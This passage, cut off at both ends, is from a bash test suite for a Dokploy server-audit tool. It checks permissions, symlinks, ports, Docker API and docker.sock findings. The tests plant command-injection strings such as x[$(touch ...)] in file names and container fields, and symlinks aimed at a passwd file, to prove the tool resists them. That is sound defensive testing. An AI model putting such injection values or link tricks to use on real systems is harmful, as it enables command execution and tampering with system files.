	healthy && install -m 644 /dev/null "$base/ssh/id" && install -m 644 /dev/null "$base/ssh/id.pub"
	expect etc-dokploy-perms warning "/etc/dokploy/ssh/id (private key, readable by everybody)\"],"
	chmod 700 "$base/ssh"
	expect etc-dokploy-perms ok
	mkdir -m 755 "$base/traefik/dynamic/certificates/shop"
	install -m 644 /dev/null "$base/traefik/dynamic/certificates/shop/chain.crt"
	expect etc-dokploy-perms ok
	install -m 644 /dev/null "$base/traefik/dynamic/certificates/shop/privkey.key"
	expect etc-dokploy-perms warning "certificates/shop/privkey.key"
	chmod 700 "$base/traefik/dynamic/certificates"
	expect etc-dokploy-perms ok
	install -m 644 /dev/null "$base/traefik/dynamic/acme.json"
	expect etc-dokploy-perms warning "chmod 600"
	chmod 600 "$base/traefik/dynamic/acme.json"
	# A name must not be able to run a command, neither here nor in the printed fix.
	touch "$base/traefik/dynamic/x"$'\n'"a[\$(echo 1 >&2)] 0 0 y"
	expect etc-dokploy-perms ok
	mkdir -m 777 "$base/a]\$(echo 1 >&2)"
	expect etc-dokploy-perms critical "(777, writable by everybody)"
	contains "a quoted name in the command" "$OUT" '\\$\\(echo'
	if ((EUID == 0)); then
		healthy && install -m 600 -o 1000 /dev/null "$base/ssh/key"
		expect etc-dokploy-perms critical "belongs to user id 1000"
		healthy && install -m 664 -g 1000 /dev/null "$base/traefik/dynamic/a.yml"
		expect etc-dokploy-perms critical "writable by group id 1000"
		healthy && install -D -m 644 -o 1000 /dev/null "$base/compose/shop/code/docker-compose.yml"
		expect etc-dokploy-perms ok # a container of the app may own it
	fi
	healthy && printf '#!/bin/sh\nexit 1\n' >"$TMP/stat" && chmod 755 "$TMP/stat"
	PATH=$TMP:$PATH expect etc-dokploy-perms skipped "the permissions of $base could not be read"
	rm "$TMP/stat"
	mv "$base" "$base.moved"
	expect etc-dokploy-perms skipped "does not exist on this node"
}

# While /etc/dokploy was open, everybody could put links there. A chmod or chown that
# follows one of them changes a file of the system.
test_check_perms_links() {
	local base=$ROOT/etc/dokploy outside=$TMP/outside link
	rm -rf "$outside" && mkdir -m 755 "$outside" && install -m 644 /dev/null "$outside/passwd" && mkdir -m 755 "$outside/dir"
	# Links of root are normal: a log in another directory, apps on another disk.
	healthy && mkdir -m 755 "$base/traefik/dynamic/logs" && install -m 644 /dev/null "$base/traefik/dynamic/logs/access.log"
	ln -s logs/access.log "$base/traefik/dynamic/access.log"
	expect etc-dokploy-perms ok '"evidence":[]'
	ln -s "$outside/passwd" "$base/schedules/x"
	ln -s /dev/null "$base/schedules/null"
	expect etc-dokploy-perms ok '"evidence":[]'
	ln -s "$outside/missing" "$base/schedules/broken"
	expect etc-dokploy-perms ok "schedules/broken leads to $outside/missing, which does not exist"
	doctor
	contains "visible for people" "$(tr -s ' \n' ' ' <<<"$OUT")" "$base/schedules/broken leads to"
	ln -s "$outside/dir" "$base/applications"
	expect etc-dokploy-perms skipped "not everything could be looked at: $base/applications leads to $outside/dir, and what is in there was not looked at"
	healthy && mv "$base" "$base.moved" && ln -s "$base.moved" "$base"
	expect etc-dokploy-perms ok '"evidence":[]'
	chmod 777 "$base.moved/traefik"
	expect etc-dokploy-perms critical "$base/traefik (777, writable by everybody)"

	# The printed commands leave everything alone that a link leads to.
	chmod 666 "$outside/passwd" && chmod 777 "$outside/dir"
	healthy && chmod 777 "$base" && rm -r "$base/ssh"
	mkdir -p "$base/compose/shop/code" && install -m 666 /dev/null "$base/traefik/dynamic/a.yml" && mkdir -m 777 "$base/other"
	install -m 644 /dev/null "$base/traefik/dynamic/certificates/x.key" && chmod 777 "$base/compose" "$base/schedules"
	ln -s "$outside/dir" "$base/ssh" && ln -s "$outside/dir" "$base/applications" && ln -s "$outside/dir" "$base/logs"
	ln -s "$outside/passwd" "$base/traefik/dynamic/acme.json" && ln -s "$outside/dir" "$base/schedules/x" && ln -s "$outside/dir" "$base/monitoring"
	doctor --only etc-dokploy-perms
	sed -n 's/^\(  Fix\)\{0,1\} *\$ //p' <<<"$OUT" | sed -E 's#chown (-h )?root:root#true#' >"$TMP/fix"
	equal "commands" 5 "$(wc -l <"$TMP/fix")"
	# Between the report and the command somebody can still replace a directory by a link.
	rm -r "$base/other" "$base/compose" && ln -s "$outside/dir" "$base/other" && ln -s "$outside/dir" "$base/compose"
	"$BASH" -e "$TMP/fix" || fail "the printed commands"
	equal "targets of links" "666 777" "$(stat -c %a "$outside/passwd" "$outside/dir" | xargs)"
	equal "everything else is repaired" "755 755 644" "$(stat -c %a "$base" "$base/schedules" "$base/traefik/dynamic/a.yml" | xargs)"

	((EUID == 0)) || return 0
	for link in ssh traefik/dynamic/acme.json schedules/x compose/shop compose/shop/code monitoring; do
		healthy && mkdir -p "$base/${link%/*}" "$base/compose/other" && rm -rf "${base:?}/$link"
		ln -s "$outside/passwd" "$base/$link" && chown -h 1000 "$base/$link"
		expect etc-dokploy-perms warning "$base/$link is a link that user id 1000 made, it leads to $outside/passwd"
		contains "what to do" "$OUT" "delete the ones that you do not know"
		lacks "no command for a link" "$OUT" '"$ '
	done
	chmod 644 "$outside/passwd"
	healthy && mkdir -p "$base/compose/shop/code" && ln -s "$outside/passwd" "$base/compose/shop/code/.env" && chown -h 1000 "$base/compose/shop/code/.env"
	expect etc-dokploy-perms ok "code/.env leads to $outside/passwd, which does not belong to the app"
}

# A link of root is no protection for the file that it leads to.
test_check_perms_link_targets() {
	local i base=$ROOT/etc/dokploy open=$TMP/open shut=$TMP/closed
	rm -rf "$open" "$shut" && mkdir "$open" "$shut" && chmod 755 "$TMP" "$open" && chmod 700 "$shut"
	install -m 666 /dev/null "$open/file" && install -m 666 /dev/null "$shut/file" && mkdir -m 777 "$open/dir"
	healthy && ln -s "$open/file" "$base/schedules/x"
	expect etc-dokploy-perms critical "$base/schedules/x leads to $open/file (666, writable by everybody)\"],"
	contains "what to do" "$OUT" '"fix":["A link does not protect what it leads to.'
	lacks "no command for the target" "$OUT" '"$ '
	healthy && ln -s "$shut/file" "$base/schedules/x"
	expect etc-dokploy-perms ok
	healthy && ln -s "$open/dir" "$base/compose"
	expect etc-dokploy-perms critical "$base/compose leads to $open/dir (777, writable by everybody)"
	healthy && mkdir -p "$base/compose/shop/code/deploy" && chmod -R go-w "$base" && install -m 666 /dev/null "$base/compose/shop/code/deploy/prod.yml"
	ln -s deploy/prod.yml "$base/compose/shop/code/docker-compose.yml"
	expect etc-dokploy-perms critical "code/docker-compose.yml leads to $base/compose/shop/code/deploy/prod.yml (666, writable by everybody)"
	chmod 700 "$base/compose"
	expect etc-dokploy-perms ok
	# A container of the app gets to its files all the same.
	ln -s ../compose/shop/code/deploy/prod.yml "$base/schedules/x"
	expect etc-dokploy-perms critical "schedules/x leads to $base/compose/shop/code/deploy/prod.yml (666, writable by everybody)"
	if ((EUID == 0)); then
		chmod 644 "$base/compose/shop/code/deploy/prod.yml" && chown -R 1000 "$base/compose/shop/code"
		expect etc-dokploy-perms critical "schedules/x leads to $base/compose/shop/code/deploy/prod.yml by way of $base/compose/shop/code (755, belongs to user id 1000)\"],"
		chown 0 "$base/compose/shop/code" "$base/compose/shop/code/deploy"
		expect etc-dokploy-perms critical "schedules/x leads to $base/compose/shop/code/deploy/prod.yml (644, belongs to user id 1000)\"],"
	fi
	# Many links must not hide one, and must not take long.
	healthy && mkdir -p "$base/compose/shop/code" && chmod -R go-w "$base"
	for i in {1..3000}; do ln -s "$open/none" "$base/compose/shop/code/$i.yml"; done
	SECONDS=0
	expect etc-dokploy-perms skipped "2950 more links were not looked at"
	ln -s "$open/file" "$base/volume-backups"
	expect etc-dokploy-perms critical "volume-backups leads to $open/file (666, writable by everybody)"
	((SECONDS < 10)) || fail "$SECONDS seconds for 3000 links"
}

# What counts is every directory and every link on the way to the target.
test_check_perms_link_ways() {
	local link base=$ROOT/etc/dokploy way=$TMP/way
	rm -rf "$way" && mkdir -m 755 "$way" "$way/safe" "$way/open" "$way/open/dir" && chmod 755 "$TMP" && chmod 777 "$way/open"
	install -m 644 /dev/null "$way/safe/file" && install -m 644 /dev/null "$way/open/dir/file"
	healthy && ln -s "$way/safe/file" "$base/schedules/x"
	expect etc-dokploy-perms ok '"evidence":[]'
	for link in "$way/open/dir/file" "$way/open/missing" "$way/safe/../open/dir/../dir/file" "$way/second"; do
		ln -sfn "$way/open/dir/file" "$way/second"
		ln -sfn "$link" "$base/schedules/x"
		expect etc-dokploy-perms critical " by way of $way/open (777, writable by everybody)\"],"
	done
	# The link in the middle can be exchanged, its target cannot.
	ln -s "$way/safe" "$way/open/middle" && ln -sfn "$way/open/middle/file" "$base/schedules/x"
	expect etc-dokploy-perms critical "schedules/x leads to $way/safe/file by way of $way/open (777, writable by everybody)"
	# In a directory like /tmp nobody can exchange the files of root, but everybody can add one.
	chmod 1777 "$way/open"
	expect etc-dokploy-perms ok '"evidence":[]'
	ln -sfn "$way/open/missing" "$base/schedules/x"
	expect etc-dokploy-perms critical "schedules/x leads to $way/open/missing by way of $way/open (1777, writable by everybody)"
	# Only root gets to the target, but not only root gets to the link on the way.
	chmod 777 "$way/open" && chmod 700 "$way/safe" && ln -sfn "$way/open/dir/file" "$way/safe/link"
	ln -sfn "$way/safe/link" "$base/schedules/x"
	expect etc-dokploy-perms critical "schedules/x leads to $way/open/dir/file by way of $way/open"
	ln -sfn "$way/safe/../open/dir/file" "$base/schedules/x"
	expect etc-dokploy-perms critical "schedules/x leads to $way/open/dir/file by way of $way/open"
	mkdir -m 777 "$way/safe/inner" && install -m 666 /dev/null "$way/safe/inner/file" && ln -sfn "$way/safe/inner/file" "$base/schedules/x"
	expect etc-dokploy-perms ok '"evidence":[]'
	ln -sfn x "$base/schedules/x"
	expect etc-dokploy-perms skipped "schedules/x leads to something that could not be looked at"

	# Directories in /etc/dokploy that are not looked at as a whole.
	healthy && mkdir -p "$base/compose/shop/code" "$base/custom" && chmod -R go-w "$base"
	ln -s ../schedules "$base/traefik/schedules" && expect etc-dokploy-perms ok '"evidence":[]'
	for link in ../compose/shop/code ../custom ../compose; do
		ln -sfn "$link" "$base/schedules/jobs"
		expect etc-dokploy-perms skipped "schedules/jobs leads to $base/${link#../}, and what is in there was not looked at"
	done
	healthy && ln -s "$way/safe" "$base/logs" && mkdir -p "$base/compose/shop" && chmod 755 "$way/safe" && ln -s "$way/safe" "$base/compose/shop/files"
	expect etc-dokploy-perms ok '"evidence":[]'
	((EUID != 0)) || chown 1000 "$way/safe" && ln -sfn "$way/open/dir" "$base/logs" && chmod 755 "$way/open"
	expect etc-dokploy-perms ok '"evidence":[]'
	chmod 777 "$way/safe"
	expect etc-dokploy-perms critical "compose/shop/files leads to $way/safe (777, writable by everybody)"
	((EUID != 0)) || chown 0 "$way/safe"
	healthy && mv "$base/traefik" "$base/traefik-config" && ln -s traefik-config "$base/traefik" && chmod 777 "$base/traefik-config/dynamic"
	expect etc-dokploy-perms skipped "traefik leads to $base/traefik-config, and what is in there was not looked at"

	# What is wrong with the place of the link is only said once.
	healthy && chmod 777 "$base" "$base/schedules" && ln -s "$way/dir" "$base/schedules/x" && mkdir "$way/dir"
	ln -s ../../schedules/x "$base/traefik/dynamic/y.yml" && chmod 755 "$way/dir"
	expect etc-dokploy-perms critical "\"evidence\":[\"$base (777, writable by everybody)\",\"$base/schedules (777, writable by everybody)\",\"$base/traefik/dynamic/y.yml leads to $way/dir, and what is in there"
	lacks "no hint about links" "$OUT" "A link does not protect"

	# /etc/dokploy itself can be a link.
	healthy && mkdir -p "$way/data" && chmod 755 "$way/data" && mv "$base" "$way/data/dokploy" && ln -s "$way/data/dokploy" "$base"
	sed -i "s#directory: /etc/dokploy#directory: $base#" "$base/traefik/traefik.yml"
	printf 'accessLog:\n  filePath: %s/traefik/dynamic/access.log\n' "$base" >>"$base/traefik/traefik.yml"
	expect etc-dokploy-perms ok '"evidence":[]'
	expect traefik-access-log warning '"$ cd'
	chmod 777 "$way/data"
	expect etc-dokploy-perms critical "$base leads to $way/data/dokploy by way of $way/data (777, writable by everybody)\"],"
	expect traefik-access-log warning
	lacks "no command, others can exchange everything" "$OUT" '"$ '
	chmod 755 "$way/data"
	for link in {1..9}; do mkdir -m 777 "$base/backup-$link"; done
	doctor --only etc-dokploy-perms
	sed -n 's/^\(  Fix\)\{0,1\} *\$ //p' <<<"$OUT" | sed -E 's#chown (-h )?root:root#true#' >"$TMP/fix"
	"$BASH" -e "$TMP/fix" || fail "the printed commands"
	expect etc-dokploy-perms ok

	# A private key behind a link.
	healthy && mkdir -p "$base/keys" "$base/traefik/dynamic/certificates/shop" && install -m 644 /dev/null "$base/keys/shop.pem"
	chmod -R go-w "$base" && ln -s ../../../../keys/shop.pem "$base/traefik/dynamic/certificates/shop/privkey.key"
	expect etc-dokploy-perms warning "certificates/shop/privkey.key (private key, readable by everybody)"
	contains "what to do" "$OUT" "A private key behind a link needs the mode 600 where it really is."
	chmod 600 "$base/keys/shop.pem"
	expect etc-dokploy-perms ok

	# Not every error means that there is nothing.
	healthy && ln -s "$way/broken/x" "$base/volume-backups"
	printf '#!/bin/bash\n[[ $* != *%q* ]] || { echo "stat: cannot statx: Transport endpoint is not connected" >&2; exit 1; }\nPATH=%q stat "$@"\n' "$way/broken" "$PATH" >"$TMP/stat"
	chmod 755 "$TMP/stat"
	PATH=$TMP:$PATH expect etc-dokploy-perms skipped "volume-backups leads to something that could not be looked at"
	rm "$TMP/stat"

	if ((EUID == 0)); then
		healthy && mkdir -p "$base/compose/shop/code" "$base/stacks" && chmod -R go-w "$base"
		install -m 644 -o 1000 /dev/null "$base/stacks/shop.yml" && ln -s ../../../stacks/shop.yml "$base/compose/shop/code/docker-compose.yml"
		expect etc-dokploy-perms critical "code/docker-compose.yml leads to $base/stacks/shop.yml (644, belongs to user id 1000)"
		healthy && mkdir -m 755 "$way/home" "$way/home/infra" && chown 1000 "$way/home" && install -m 644 /dev/null "$way/home/infra/x.yml"
		ln -s "$way/home/infra/x.yml" "$base/traefik/dynamic/x.yml"
		expect etc-dokploy-perms critical "x.yml leads to $way/home/infra/x.yml by way of $way/home (755, belongs to user id 1000)"
	fi
	chmod 700 "$TMP"
}

# On an old server every user can choose the names in /etc/dokploy.
test_check_perms_names() {
	local i long deep base=$ROOT/etc/dokploy
	healthy && mkdir -m 777 "$base/traefik " "$base/end"$'\n' "$base/ start"
	expect etc-dokploy-perms critical "/etc/dokploy/traefik\\\\  (777, writable by everybody)"
	lacks "the real directory" "$OUT" "/etc/dokploy/traefik (777"
	doctor --only etc-dokploy-perms
	sed -n 's/^\(  Fix\)\{0,1\} *\$ //p' <<<"$OUT" | sed -E 's#chown (-h )?root:root#true#' >"$TMP/fix"
	"$BASH" -e "$TMP/fix" || fail "the printed commands"
	expect etc-dokploy-perms ok
	# So many long paths do not fit into one command.
	printf -v long '%0200d' 0
	healthy && chmod 777 "$base" && deep=$base/schedules
	for i in {1..15}; do deep+=/$long; done
	mkdir -p "$deep" && chmod -R go-w "$base/schedules"
	(cd "$deep" && for i in {1..1500}; do : >"$long$i"; done && chmod -R go-w .)
	expect etc-dokploy-perms critical "$base (777, writable by everybody)\"],"
	rm -rf "$base/schedules"
	# One command for a few directories, another one for very many.
	healthy
	for i in {1..3000}; do mkdir -m 777 "$base/$long$i"; done
	SECONDS=0
	expect etc-dokploy-perms critical "and 2992 more"
	contains "a short command" "$OUT" "\$ find $base/ -mindepth 1 -maxdepth 1 -type d ! -name applications ! -name compose ! -type l -exec"
	((SECONDS < 10)) || fail "$SECONDS seconds for 3000 directories"
	doctor --only etc-dokploy-perms
	sed -n 's/^\(  Fix\)\{0,1\} *\$ //p' <<<"$OUT" | sed -E 's#chown (-h )?root:root#true#' >"$TMP/fix"
	"$BASH" -e "$TMP/fix" || fail "the printed commands"
	expect etc-dokploy-perms ok
	# A path without an answer is not a good one.
	healthy && printf '#!/bin/bash\nPATH=%q stat "$@" | tail -z -n +2\n' "$PATH" >"$TMP/stat" && chmod 755 "$TMP/stat"
	PATH=$TMP:$PATH expect etc-dokploy-perms skipped "1 of 7 paths in $base could not be read"
	rm "$TMP/stat"
}

test_check_ports() {
	healthy && expect admin-port ok
	expect published-ports ok
	# Host mode: the port is on the service and on its container, IPv4 and IPv6.
	change services '1a P|svc1|3000|"tcp"|3000|"host"'
	append containers 'P|c1|"3000/tcp"|{"HostIp":"0.0.0.0","HostPort":"3000"}' 'P|c1|"3000/tcp"|{"HostIp":"::","HostPort":"3000"}'
	expect admin-port warning "docker service update --publish-rm published=3000,target=3000,mode=host dokploy"
	expect admin-port warning "no domain is configured"
	echo "rule: Host('panel.example.com')" >"$ROOT/etc/dokploy/traefik/dynamic/dokploy.yml"
	expect admin-port warning
	lacks "with a domain" "$OUT" "no domain is configured"
	expect published-ports ok

	healthy && change services '1a P|svc1|3000|"tcp"|8443|"ingress"'
	expect admin-port warning "published=8443,target=3000,mode=ingress"

	# Ingress port of a database, once from the endpoint and once from the spec.
	healthy && append services 'P|svc3|5432|"tcp"|15432|"ingress"' 'P|svc3|5432|"tcp"|15432|"ingress"' 'P|svc3|9000|"udp"|9000|"host"'
	expect published-ports warning '"evidence":["15432/tcp on all interfaces: PostgreSQL, Shop / production / web (shop-web-abc123)","9000/udp on all interfaces: Shop / production / web (shop-web-abc123)"]'
	expect published-ports warning "1 port(s) of databases"
	lacks "UFW is off" "$OUT" "UFW"
	echo ENABLED=yes >"$ROOT/etc/ufw/ufw.conf"
	expect published-ports warning 'so \"ufw deny\" has no effect'
	echo '# BEGIN UFW AND DOCKER' >"$ROOT/etc/ufw/after.rules"
	expect published-ports warning "has the ufw-docker rules"

	# Plain containers with an address.
	healthy && append ps c4 && append containers \
		'C|c4|0|0|"2026-01-01T00:00:00Z"|"running"||"/cache"|"redis:7"|"local"||"/nonexistent"|"bridge"|||||' \
		'P|c4|"6379/tcp"|{"HostIp":"127.0.0.1","HostPort":"6379"}' 'P|c4|"6380/tcp"|{"HostIp":"192.168.1.5","HostPort":"6380"}' \
		'P|c4|"7000/tcp"|{"HostIp":"::1","HostPort":"7000"}'
	expect published-ports info '"title":"1 port(s) are open on a private address","evidence":["6380/tcp on 192.168.1.5 (a private address): cache"]'
	change containers '/192.168.1.5/d'
	expect published-ports ok "Docker opens no port to other machines"
	append containers 'P|c4|"6379/tcp"|{"HostIp":"203.0.113.10","HostPort":"16379"}'
	expect published-ports warning "16379/tcp on 203.0.113.10: Redis, cache"
	change containers '/203.0.113.10/d'
	append containers 'P|c4|"25565/tcp"|{"HostIp":"","HostPort":"25565"}'
	expect published-ports info "25565/tcp on all interfaces: cache"
	change containers '/25565/d; /^C\|c4/s/bridge/host/'
	expect published-ports info "cache uses the host network, Docker does not know its ports: not checked"
}

test_check_docker_api() {
	healthy && expect docker-api ok
	write warnings "[DEPRECATION NOTICE]: API is accessible on http://127.0.0.1:2375 without encryption."
	expect docker-api warning "tcp://127.0.0.1:2375"
	write warnings "[DEPRECATION NOTICE]: API is accessible on https://0.0.0.0:2376 without TLS client verification."
	expect docker-api critical "tcp://0.0.0.0:2376"
	write warnings "WARNING: API is accessible on http://[::]:2375 without encryption."
	expect docker-api critical "tcp://[::]:2375"
	healthy && echo '{"hosts": ["unix:///var/run/docker.sock", "tcp://0.0.0.0:2375"]}' >"$ROOT/etc/docker/daemon.json"
	expect docker-api warning "becomes active when Docker restarts"
	contains "test the file before the restart" "$OUT" "dockerd --validate --config-file=$ROOT/etc/docker/daemon.json && systemctl restart docker"
	echo '{"hosts": ["tcp://0.0.0.0:2376"], "tlsverify": true}' >"$ROOT/etc/docker/daemon.json"
	expect docker-api ok
	echo '{"hosts": ["tcp://0.0.0.0:2376"], "tls": true}' >"$ROOT/etc/docker/daemon.json"
	expect docker-api ok # that also asks for a certificate
	echo '{"hosts": ["tcp://0.0.0.0:2376"], "tls": true, "tlsverify": false}' >"$ROOT/etc/docker/daemon.json"
	expect docker-api warning "does not check client certificates"
	touch -d '1 minute' "$ROOT/var/run/docker.pid" # dockerd was started after that and has no warning
	expect docker-api ok
}

test_check_live_restore() {
	healthy && expect live-restore ok
	echo '{"live-restore": true}' >"$ROOT/etc/docker/daemon.json"
	expect live-restore critical
	lacks "not active yet" "$OUT" "accepted it on a reload"
	write info '29.1.0|active|true|/var/lib/docker|true|1'
	expect live-restore critical "accepted it on a reload"
	# dockerd with another configuration file, in both spellings.
	healthy && mkdir "$ROOT/proc/7" && echo 7 >"$ROOT/var/run/docker.pid"
	echo '{"live-restore": true}' >"$ROOT/etc/other.json"
	printf 'dockerd\0--config-file\0%s\0' "$ROOT/etc/other.json" >"$ROOT/proc/7/cmdline"
	expect live-restore critical "/etc/other.json"
	printf 'dockerd\0--config-file=%s\0' "$ROOT/etc/other.json" >"$ROOT/proc/7/cmdline"
	expect live-restore critical "/etc/other.json"
}

test_check_daemon_json() {
	healthy && expect live-restore ok
	write dockerd 'unable to configure the Docker daemon with file x: invalid character SECRETVALUE'
	expect live-restore critical "Docker will not start again after the next restart ($ROOT/etc/docker/daemon.json is not valid)"
	lacks "message of dockerd" "$OUT" SECRETVALUE
	echo '{ // "live-restore": true' >"$ROOT/etc/docker/daemon.json"
	expect live-restore critical 'Also set \"live-restore\": false'
	rm "$ROOT/etc/docker/daemon.json"
	expect live-restore ok '"evidence":[]'
	# Docker before version 23, or no dockerd here.
	healthy && write dockerd 'unknown flag: --validate'
	expect live-restore ok "could not be tested for errors with dockerd --validate"
	doctor
	contains "visible for people" "$OUT" "daemon.json could not be tested for errors"
}

test_check_logs() {
	local logs=$TMP/logs
	mkdir -p "$logs"
	healthy && expect log-rotation ok "the container logs are limited in size"
	change containers "s/\|\"10m\"\|/||/; s#/nonexistent#$logs#"
	truncate -s 2M "$logs/c3-json.log"
	expect log-rotation info "largest now: 2 MB"
	contains "test the file before the restart" "$OUT" "dockerd --validate --config-file=$ROOT/etc/docker/daemon.json && systemctl restart docker"
	change containers '/^C\|c2/s/running/exited/' # a stopped container with an empty log
	expect log-rotation info "size limit: 2 (largest now: 2 MB)"
	truncate -s 600M "$logs/c3-json.log"
	expect log-rotation warning "600 MB, dokploy-traefik, "
	truncate -s 400M "$logs"/c{1,2,3}-json.log
	truncate -s 1000M "$logs/c1-json.log.1" # a rotated part counts too
	expect log-rotation warning "1.3 GB, dokploy, "
	change containers 's/"json-file"/"journald"/'
	expect log-rotation ok "no container uses the json-file log driver"
}

# Bash runs the command in x[$(command)] when it calculates with this text. Whoever
# can create a container, or got into the one of the database, must not get that far.
test_hostile_input() {
	local mark=$TMP/executed evil field
	evil="x[\$(touch $mark)]"
	healthy && append ps c4 && append containers "C|c4|$evil|$evil|\"$(date -u +%Y-%m-%dT%H:%M:%SZ)\"|\"running\"||\"/x\"|\"x\"|\"json-file\"|\"10m\\n\\x1fC\\x1fc9\\x1f$evil\"|\"/nonexistent\"|\"$evil\"||\"$evil\"||\"$evil\"|"
	change services "/^S\|svc3/s/svc3\|2/svc3|$(sed 's/[&/\\]/\\&/g' <<<"$evil")/"
	append services "P|svc3|$evil|\"$evil\"|$evil|\"$evil\""
	append tasks "svc3|\"$evil\"|\"failed\"|\"$evil\"|$evil|\"$evil\"|c4"
	for field in "$evil|1|1" "1|$evil|0" "1|1|$evil"; do
		write admins "$field"
		doctor --json
		equal "a report for all checks" 19 "$(grep -c '^{"id":' <<<"$OUT")"
		contains "no guess about the accounts" "$OUT" '{"id":"admin-2fa","status":"skipped"'
	done
	write users-orch-lab "$evil"
	write auth-secret-file "$evil"
	write service-env '"BETTER_AUTH_SECRET_FILE=/run/secrets/x"' '"POSTGRES_PASSWORD_FILE=/run/secrets/postgres_password"'
	write dokploy-backup "t|done|$evil"
	write db-backups "$evil|$evil|backup|done|$evil"
	write app-package "\"version\": \"$evil\""
	change containers 's/traefik:v3.8.3/traefik:latest/' && write traefik-version "Version: $evil"
	write service-image dokploy/dokploy:latest
	doctor
	contains "the end of the report" "$OUT" "Summary: "
	expect auth-secret skipped "could not be read"
	expect compromise-signs ok "the Dokploy accounts were not looked at: unexpected answer"
	expect traefik-version skipped "could not be determined"
	if [[ -e $mark ]]; then fail "a command from a container was executed"; else pass; fi
}

# Everything that Docker does not make up itself has to come through %q.
test_templates_are_quoted() {
	local allowed raw
	allowed=$(printf '%s\n' '{{.ID}}' '{{$.ID}}' '{{.ServiceID}}' '{{.ContainerID}}' '{{.ExitCode}}' '{{.State.ExitCode}}' '{{.RestartCount}}' \
		'{{.TargetPort}}' '{{.PublishedPort}}' '{{.ReadOnly}}' '{{.Spec.Mode.Replicated.Replicas}}')
	raw=$(sed -n '/^collect_services()/,/^# running_container/p' "$TMP/doctor" | sed 's/\\\$/$/g' | grep -oE '\{\{\$?\.[A-Za-z.]*\}\}' | sort -u | grep -vxF "$allowed")
	equal "fields without %q" "" "$raw"
	equal "fields without a limit" "$(grep -c 'service inspect dokploy --format .*"%q"' "$TMP/doctor")" "$(grep -c '%q\\\{0,1\}" [$.]' "$TMP/doctor")"
}

test_check_docker_sock() {
	healthy && expect docker-sock ok
	append ps c4 && append containers 'C|c4|0|0|"2026-01-01T00:00:00Z"|"running"||"/portainer"|"portainer"|"local"||"/nonexistent"|"bridge"|||||' \
		'M|c4|"/var/run/docker.sock"|true'
	expect docker-sock info "portainer: /var/run/docker.sock (mounted read-only, that does not protect)"
	append containers 'P|c4|"9443/tcp"|{"HostIp":"0.0.0.0","HostPort":"9443"}'
	expect docker-sock warning "has a port open on all interfaces"
	change containers '/^P\|c4/d; /^C\|c4/s/\|"bridge"\|/|"bridge"|"true"/'
	expect docker-sock warning "reachable through Traefik"
	change containers '/^C\|c4/s/"true"//; s#^M\|c4\|"/var/run/docker.sock"#M|c4|"/"#'
	expect docker-sock info "portainer: /"
	echo "rule: Host('x')" >"$ROOT/etc/dokploy/traefik/dynamic/portainer.yml"
	expect docker-sock warning "reachable through Traefik"
	# The mount and the domain of a stack are on the service. Its task can run on another node.
	healthy && change services '/^S\|svc3/s/"any"\|/"any"|"true"/' && append services 'M|svc3|"/var/run/docker.sock"|true'
	expect docker-sock warning '"evidence":["Shop / production / web (shop-web-abc123): /var/run/docker.sock, reachable through Traefik (mounted read-only'
	append ps c4 && append containers 'C|c4|0|0|"2026-01-01T00:00:00Z"|"running"||"/shop-web-abc123.1.x"|"x"|"local"||"/nonexistent"|"default"|||||' \
		'M|c4|"/var/run/docker.sock"|true' && change tasks 's/\|c7$/|c4/'
	expect docker-sock warning "$(grep -o '"evidence":\["Shop[^]]*\]' <<<"$OUT")" # the container of the service is not a second one
	# A container cannot pass for a part of Dokploy, whatever its labels say.
	healthy && append ps c4 && append containers 'C|c4|0|0|"2026-01-01T00:00:00Z"|"running"||"/x"|"x"|"local"||"/nonexistent"|"bridge"||"Dokploy"|||"dokploy"' \
		'M|c4|"/var/run/docker.sock"|false'
	expect docker-sock info "Dokploy / dokploy (x): /var/run/docker.sock"
	# Traefik reads the label like that.
	for value in 1 t T True TRUE; do
		healthy && append ps c4 && append containers "C|c4|0|0|\"2026-01-01T00:00:00Z\"|\"running\"||\"/x\"|\"x\"|\"local\"||\"/nonexistent\"|\"bridge\"|\"$value\"||||" \
			'M|c4|"/var/run/docker.sock"|false'
		expect docker-sock warning "reachable through Traefik"
	done
	change containers 's/"TRUE"/"false"/'
	expect docker-sock info
	# The same place under another name.
	ln -s / "$TMP/root-link" && ln -s /var/run "$TMP/run-link"
	healthy && append ps c4 && append containers 'C|c4|0|0|"2026-01-01T00:00:00Z"|"running"||"/x"|"x"|"local"||"/nonexistent"|"bridge"|||||' \
		"M|c4|\"$TMP/root-link\"|false" "M|c4|\"$TMP/run-link\"|false" "M|c4|\"$TMP\"|false" 'M|c4|"a-volume"|false' 'M|c4|"/nonexistent"|false'
	expect docker-sock info "\"evidence\":[\"x: $TMP/root-link, which is /\",\"x: $TMP/run-link, which is /var/run\"]"
	printf '#!/bin/sh\ncase $* in *slow*) sleep 60 ;; esac\nexec /usr/bin/stat "$@"\n' >"$TMP/stat" && chmod 755 "$TMP/stat"
	healthy && append containers 'M|c2|"/slow"|false' && sed -i 's/local wait=5/local wait=1/' "$TMP/doctor"
	append ps c4 && append containers 'C|c4|0|0|"2026-01-01T00:00:00Z"|"running"||"/x"|"x"|"local"||"/nonexistent"|"bridge"|||||' 'M|c4|"/slow"|false'
	PATH=$TMP:$PATH expect docker-sock ok '"evidence":["x: /slow did not answer and was not looked at"]'
	# Many containers on the same drive, and many directories of it.
	for i in {10..29}; do
		append ps "c$i"
		append containers "C|c$i|0|0|\"2026-01-01T00:00:00Z\"|\"running\"||\"/x$i\"|\"x\"|\"local\"||\"/nonexistent\"|\"bridge\"|||||" "M|c$i|\"/slow\"|false" "M|c$i|\"/slow/$i\"|false"
	done
	append containers "M|c29|\"$TMP/root-link\"|false"
	SECONDS=0
	PATH=$TMP:$PATH expect docker-sock info "x29: $TMP/root-link, which is /"
	contains "a short list" "$OUT" '"and 37 more mounts were not looked at"'
	((SECONDS < 20)) || fail "$SECONDS seconds for a drive that does not answer"
	rm "$TMP/stat"
	# The real name has a control character, and Docker writes it as \x01.
	healthy && append ps c4 && append containers 'C|c4|0|0|"2026-01-01T00:00:00Z"|"running"||"/x"|"x"|"local"||"/nonexistent"|"bridge"|||||' 'M|c4|"/srv/a\x01b/docker.sock"|false'
	expect docker-sock ok '/docker.sock has unusual characters and was not looked at"]'
}

# The name of a container is free as long as no other container has it. The services of
# Dokploy have containers with longer names, so their own names are free.
test_names_of_dokploy() {
	local name label
	for name in dokploy dokploy-postgres dokploy-redis dokploy-agent dokploy-vector dokploy-cadvisor dokploy-monitoring shop-web-abc123; do
		label="$name (container)"
